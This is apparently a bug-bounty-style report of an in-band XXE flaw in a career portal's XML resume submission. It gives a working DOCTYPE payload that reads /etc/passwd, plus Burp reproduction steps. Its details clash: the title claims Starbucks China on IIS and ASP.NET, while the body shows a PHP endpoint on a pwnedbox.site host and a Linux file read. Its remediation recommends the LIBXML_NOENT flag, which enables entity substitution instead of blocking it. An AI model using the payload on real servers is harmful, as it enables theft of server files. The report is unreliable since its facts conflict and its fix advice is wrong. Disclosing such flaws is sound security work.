## Title
XXE via XML Resume Upload Starbucks China Career Portal (IIS + ASP.NET)
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://careers-api.pwnedbox.site/index.php

The TalentBridge Career Portal submits job application data as XML
(Content-Type: application/xml) when a user fills in and submits the
application form. The server-side XML parser processes external entity
declarations without restriction, allowing an attacker to inject a
DOCTYPE with an external entity referencing local files via the
file:// protocol.

The injected entity value is reflected in the JSON response under the
parsed field values, making this a Classic (in-band) XXE vulnerability.
The personal information fields in the <resume> XML structure —
including name, email, and phone — are all vulnerable to entity
expansion.

## Steps to Reproduce
1. Navigate to https://careers-api.pwnedbox.site/ and fill in the
   application form (Full Name, Email, Phone, Objective, Experience,
   Education) and click Submit.
2. Intercept the outgoing POST request to /index.php in Burp Suite.
   Normal request body:
   <?xml version="1.0" encoding="UTF-8"?>
   <resume>
     <personal>
       <name>Jane Smith</name>
       <email>jsmith@example.com</email>
       <phone>+1-555-0100</phone>
     </personal>
     ...
   </resume>
3. Confirm Content-Type is application/xml — the app parses user
   input as XML.
4. Send the request to Repeater and replace the body with the
   following XXE payload:
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
   <resume>
     <personal>
       <name>&payload;</name>
       <email>&payload;</email>
       <phone>&payload;</phone>
     </personal>
   </resume>
5. Send the request. The full contents of /etc/passwd are reflected
   in the "name" field of the JSON response.

## POC (Proof of Concept)
<img width="1920" height="1025" alt="1" src="https://github.com/user-attachments/assets/e0292e03-f64c-404b-9356-4d19afe4ca65" />
<img width="1908" height="1028" alt="2" src="https://github.com/user-attachments/assets/d4dfd5d4-3c29-445b-966f-fa112dce6ace" />

## Impact
An attacker can read arbitrary local files from the server by injecting
external entity references into the XML resume submission body. The
full /etc/passwd was retrieved and reflected in the response. This
could be used to read application config files, .env files, or other
sensitive server-side files.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags, or call
   libxml_disable_entity_loader(true) in PHP < 8.0.
2. Disable DOCTYPE declarations entirely if not required.
3. Switch the resume submission API to accept JSON instead of XML —
   eliminates the XXE attack surface completely.
